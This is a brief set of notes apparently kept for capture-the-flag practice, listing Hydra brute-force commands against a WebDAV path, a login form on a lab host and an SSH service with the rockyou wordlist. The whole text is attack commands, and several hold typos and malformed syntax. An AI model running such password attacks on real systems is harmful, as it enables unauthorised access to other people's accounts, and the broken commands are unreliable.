#Webdav
hydera -L /usr/share/wordlists/metasploit/ -P $PASS  0.0.0.0 http-get /webdav/ 


hydra -l names.txt -P HELO lookup.thm http -post-form "/login.php?:username:^USER^&passwoed=HELO:Wrong username or password. Please try again.\

**hydra -t 16 -l USERNAME -P /usr/share/wordlists/rockyou.txt -vV 10.49.174.124 ssh**


-s PORT